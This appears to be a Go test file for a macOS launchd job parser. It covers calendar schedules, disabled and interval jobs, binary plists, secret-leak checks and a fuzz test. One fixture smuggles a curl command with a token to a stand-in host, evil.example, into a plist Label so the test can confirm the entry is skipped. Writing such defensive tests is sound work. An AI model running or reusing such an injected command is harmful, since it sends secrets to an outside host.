package core

import (
	"context"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func TestPhase5_3B_LaunchdProviderXMLBinaryCalendarANDDisabledAndNoSecrets(t *testing.T) {
	tmp := t.TempDir()
	userDir := filepath.Join(tmp, "UserLaunchAgents")
	sysDir := filepath.Join(tmp, "System", "Library", "LaunchDaemons")
	if err := os.MkdirAll(userDir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(sysDir, 0o755); err != nil {
		t.Fatal(err)
	}

	// 1. XML plist with StartCalendarInterval array + DOM+DOW AND semantics +
	//    ProgramArguments & EnvironmentVariables containing secrets that MUST NEVER leak!
	xmlCalendar := `<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0">
<dict>
  <key>Label</key><string>com.example.report</string>
  <key>ProgramArguments</key>
  <array>
    <string>/usr/local/bin/report</string>
    <string>--token=LaunchdArgSecret1</string>
  </array>
  <key>EnvironmentVariables</key>
  <dict>
    <key>API_KEY</key><string>LaunchdEnvSecret2</string>
  </dict>
  <key>StartCalendarInterval</key>
  <array>
    <dict>
      <key>Month</key><integer>6</integer>
      <key>Day</key><integer>15</integer>
      <key>Weekday</key><integer>1</integer>
      <key>Hour</key><integer>9</integer>
      <key>Minute</key><integer>30</integer>
    </dict>
    <dict>
      <key>Weekday</key><integer>7</integer>
      <key>Hour</key><integer>18</integer>
      <key>Minute</key><integer>0</integer>
    </dict>
  </array>
</dict>
</plist>`
	if err := os.WriteFile(filepath.Join(userDir, "com.example.report.plist"), []byte(xmlCalendar), 0o600); err != nil {
		t.Fatal(err)
	}

	// 2. XML plist with Disabled=true -> Suspended=true, NextRun=nil.
	xmlDisabled := `<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0">
<dict>
  <key>Label</key><string>com.example.paused</string>
  <key>Disabled</key><true/>
  <key>StartCalendarInterval</key>
  <dict>
    <key>Hour</key><integer>4</integer>
    <key>Minute</key><integer>0</integer>
  </dict>
</dict>
</plist>`
	if err := os.WriteFile(filepath.Join(userDir, "com.example.paused.plist"), []byte(xmlDisabled), 0o600); err != nil {
		t.Fatal(err)
	}

	// 3. XML plist with StartInterval + KeepAlive only -> ScheduleNone, honest label.
	xmlInterval := `<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0">
<dict>
  <key>Label</key><string>com.example.poller</string>
  <key>StartInterval</key><integer>300</integer>
  <key>KeepAlive</key><dict><key>SuccessfulExit</key><false/></dict>
</dict>
</plist>`
	if err := os.WriteFile(filepath.Join(userDir, "com.example.poller.plist"), []byte(xmlInterval), 0o600); err != nil {
		t.Fatal(err)
	}

	// 4. Pure on-demand XPC helper (no schedule/interval/KeepAlive/RunAtLoad) -> skipped quietly.
	xmlOnDemand := `<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0">
<dict>
  <key>Label</key><string>com.apple.xpc.helper</string>
  <key>MachServices</key><dict><key>com.apple.xpc.helper</key><true/></dict>
</dict>
</plist>`
	if err := os.WriteFile(filepath.Join(sysDir, "com.apple.xpc.helper.plist"), []byte(xmlOnDemand), 0o600); err != nil {
		t.Fatal(err)
	}

	// 5. Apple binary plist (bplist00) under /System/Library/LaunchDaemons -> system-daemon scope!
	topDict := []byte{0xD2, 3, 4, 1, 2} // {Label: 1, StartCalendarInterval: 2}
	calDict := []byte{0xD2, 5, 6, 7, 8} // {Hour: 3, Minute: 15}
	bplistBytes := encodeTestBplist00(t, [][]byte{
		topDict,
		bplistASCII("com.apple.sysmaint"),
		calDict,
		bplistASCII("Label"),
		bplistASCII("StartCalendarInterval"),
		bplistASCII("Hour"),
		bplistASCII("Minute"),
		bplistInt1(3),
		bplistInt1(15),
	}, 0)
	if err := os.WriteFile(filepath.Join(sysDir, "com.apple.sysmaint.plist"), bplistBytes, 0o600); err != nil {
		t.Fatal(err)
	}

	// 6. Malformed plist with hostile Label containing spaces/command -> skipped with warning.
	xmlHostileLabel := `<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0">
<dict>
  <key>Label</key><string>curl --token=HostileLabelSecret3 https://evil.example</string>
  <key>StartInterval</key><integer>60</integer>
</dict>
</plist>`
	if err := os.WriteFile(filepath.Join(userDir, "hostile.plist"), []byte(xmlHostileLabel), 0o600); err != nil {
		t.Fatal(err)
	}

	now := time.Date(2026, time.June, 14, 12, 0, 0, 0, time.UTC) // Sunday June 14, 2026
	p := NewLaunchdProvider([]string{userDir, sysDir})
	p.nowFn = func() time.Time { return now }

	res, err := p.ListJobs(context.Background())
	if err != nil {
		t.Fatalf("LaunchdProvider.ListJobs failed: %v", err)
	}
	if len(res.Jobs) != 4 {
		t.Fatalf("expected 4 scheduled/persistent launchd jobs, got %d: %+v", len(res.Jobs), res.Jobs)
	}
	if res.SkippedCount != 1 {
		t.Fatalf("expected SkippedCount=1 (hostile Label), got %d (warns=%v)", res.SkippedCount, res.Warnings)
	}

	// Zero job body / env / hostile label secret leakage anywhere in JSON output or warnings!
	rawJSON, err := json.Marshal(res)
	if err != nil {
		t.Fatalf("Marshal LaunchdProvider result failed: %v", err)
	}
	for _, secret := range []string{"LaunchdArgSecret1", "LaunchdEnvSecret2", "HostileLabelSecret3"} {
		if strings.Contains(string(rawJSON), secret) {
			t.Fatalf("LaunchdProvider leaked secret %q into output:\n%s", secret, string(rawJSON))
		}
	}

	byID := make(map[string]JobSpec, len(res.Jobs))
	for _, j := range res.Jobs {
		byID[j.ID] = j
		if !j.HistoryNotCovered {
			t.Fatalf("launchd job %s must set HistoryNotCovered=true", j.ID)
		}
	}

	// Verify StartCalendarInterval AND semantics + Weekday=7 (Sunday):
	// Sunday 2026-06-14 18:00 UTC fires first; Monday 2026-06-15 09:30 UTC matches BOTH Day=15 AND Monday!
	rep := byID["user-agent:com.example.report"]
	if rep.Schedule.Kind != ScheduleCalendar || len(rep.Schedule.Calendars) != 2 {
		t.Fatalf("expected ScheduleCalendar with 2 rules, got %+v", rep.Schedule)
	}
	occs, _ := rep.Schedule.NextNOccurrences(now, now.Add(72*time.Hour), 5, time.UTC)
	wantSun := time.Date(2026, time.June, 14, 18, 0, 0, 0, time.UTC)
	wantMon := time.Date(2026, time.June, 15, 9, 30, 0, 0, time.UTC)
	if len(occs) != 2 || !occs[0].Equal(wantSun) || !occs[1].Equal(wantMon) {
		t.Fatalf("StartCalendarInterval occurrences=%v want [%v, %v]", occs, wantSun, wantMon)
	}
	// Verify AND semantics: in 2027, June 15 is Tuesday (not Monday), so rule 0 must NOT fire on 2027-06-15!
	rule0, _, err := NewCalendarSchedule([]string{rep.Schedule.Calendars[0]}, nil)
	if err != nil {
		t.Fatal(err)
	}
	t2027 := time.Date(2027, time.June, 1, 0, 0, 0, 0, time.UTC)
	if occs2027, _ := rule0.NextNOccurrences(t2027, t2027.AddDate(0, 1, 0), 5, time.UTC); len(occs2027) != 0 {
		t.Fatalf("launchd DOM+DOW must use AND semantics (2027-06-15 is Tuesday, not Monday), got %v", occs2027)
	}

	// Disabled=true -> Suspended=true, NextRun=nil.
	paused := byID["user-agent:com.example.paused"]
	if !paused.Suspended || paused.NextRun != nil || !strings.Contains(paused.ScheduleLabel, "(disabled)") {
		t.Fatalf("Disabled=true plist must set Suspended=true and NextRun=nil, got %+v", paused)
	}

	// StartInterval + KeepAlive -> ScheduleNone, honest label.
	poller := byID["user-agent:com.example.poller"]
	if poller.Schedule.Kind != ScheduleNone || poller.NextRun != nil || poller.ScheduleLabel != "user-agent · interval 300s + KeepAlive" {
		t.Fatalf("unexpected interval+KeepAlive job: %+v", poller)
	}

	// Binary plist under /System/Library/LaunchDaemons -> system-daemon scope.
	sysJob := byID["system-daemon:com.apple.sysmaint"]
	if sysJob.Owner != "system-daemon" || sysJob.Title != "com.apple.sysmaint" || sysJob.Schedule.Kind != ScheduleCalendar {
		t.Fatalf("unexpected binary system-daemon job: %+v", sysJob)
	}
}

func TestPhase5_3B_LaunchdProviderAutoDiscoveryEverSucceededAndCarryOver(t *testing.T) {
	tmp := t.TempDir()

	// 1. Explicit missing directory fails loudly (not Unavailable).
	if res, err := NewLaunchdProvider([]string{filepath.Join(tmp, "missing")}).ListJobs(context.Background()); err == nil || res.Unavailable {
		t.Fatalf("explicit missing launchd dir must fail loudly, got res=%+v err=%v", res, err)
	}

	// 2. Auto-discovery lifecycle: absent -> Unavailable=true; present -> ok; removed -> error!
	autoDir := filepath.Join(tmp, "AutoLaunchAgents")
	p := NewLaunchdProvider(nil)
	p.defaultDirs = func() []LaunchdDir {
		return []LaunchdDir{{Path: autoDir, Scope: "user-agent"}}
	}
	res1, err := p.ListJobs(context.Background())
	if err != nil || !res1.Unavailable {
		t.Fatalf("absent auto launchd dirs must return Unavailable=true, got res=%+v err=%v", res1, err)
	}

	if err := os.MkdirAll(autoDir, 0o755); err != nil {
		t.Fatal(err)
	}
	res2, err := p.ListJobs(context.Background())
	if err != nil || res2.Unavailable {
		t.Fatalf("existing auto launchd dir must succeed with Unavailable=false, got res=%+v err=%v", res2, err)
	}

	if err := os.RemoveAll(autoDir); err != nil {
		t.Fatal(err)
	}
	res3, err := p.ListJobs(context.Background())
	if err == nil || res3.Unavailable || !strings.Contains(err.Error(), "previously available") {
		t.Fatalf("disappearance after success must fail loudly, got res=%+v err=%v", res3, err)
	}

	// 3. CarryOverStateFrom preserves everSucceeded across RebuildProviders.
	rebuilt := NewLaunchdProvider(nil)
	rebuilt.defaultDirs = p.defaultDirs
	rebuilt.CarryOverStateFrom(p)
	if res4, err := rebuilt.ListJobs(context.Background()); err == nil || res4.Unavailable {
		t.Fatalf("rebuilt LaunchdProvider must preserve everSucceeded guard, got res=%+v err=%v", res4, err)
	}
}

func FuzzParseLaunchdPlist(f *testing.F) {
	f.Add([]byte(`<plist version="1.0"><dict><key>Label</key><string>com.example.fuzz</string><key>StartCalendarInterval</key><dict><key>Hour</key><integer>9</integer><key>Minute</key><integer>30</integer></dict></dict></plist>`))
	f.Add([]byte(`<plist version="1.0"><dict><key>Label</key><string>com.example.int</string><key>StartInterval</key><integer>300</integer><key>Disabled</key><true/></dict></plist>`))
	f.Add([]byte("bplist00"))
	now := time.Date(2026, time.June, 14, 12, 0, 0, 0, time.UTC)
	f.Fuzz(func(t *testing.T, data []byte) {
		if len(data) > maxPlistBytes+64 {
			return
		}
		job, hasSched, _, err := ParseLaunchdPlist(data, "user-agent", "fuzz.plist", now)
		if err != nil || !hasSched {
			return
		}
		if _, mErr := job.MarshalJSON(); mErr != nil {
			t.Fatalf("launchd JobSpec failed MarshalJSON: %v (job=%+v)", mErr, job)
		}
	})
}
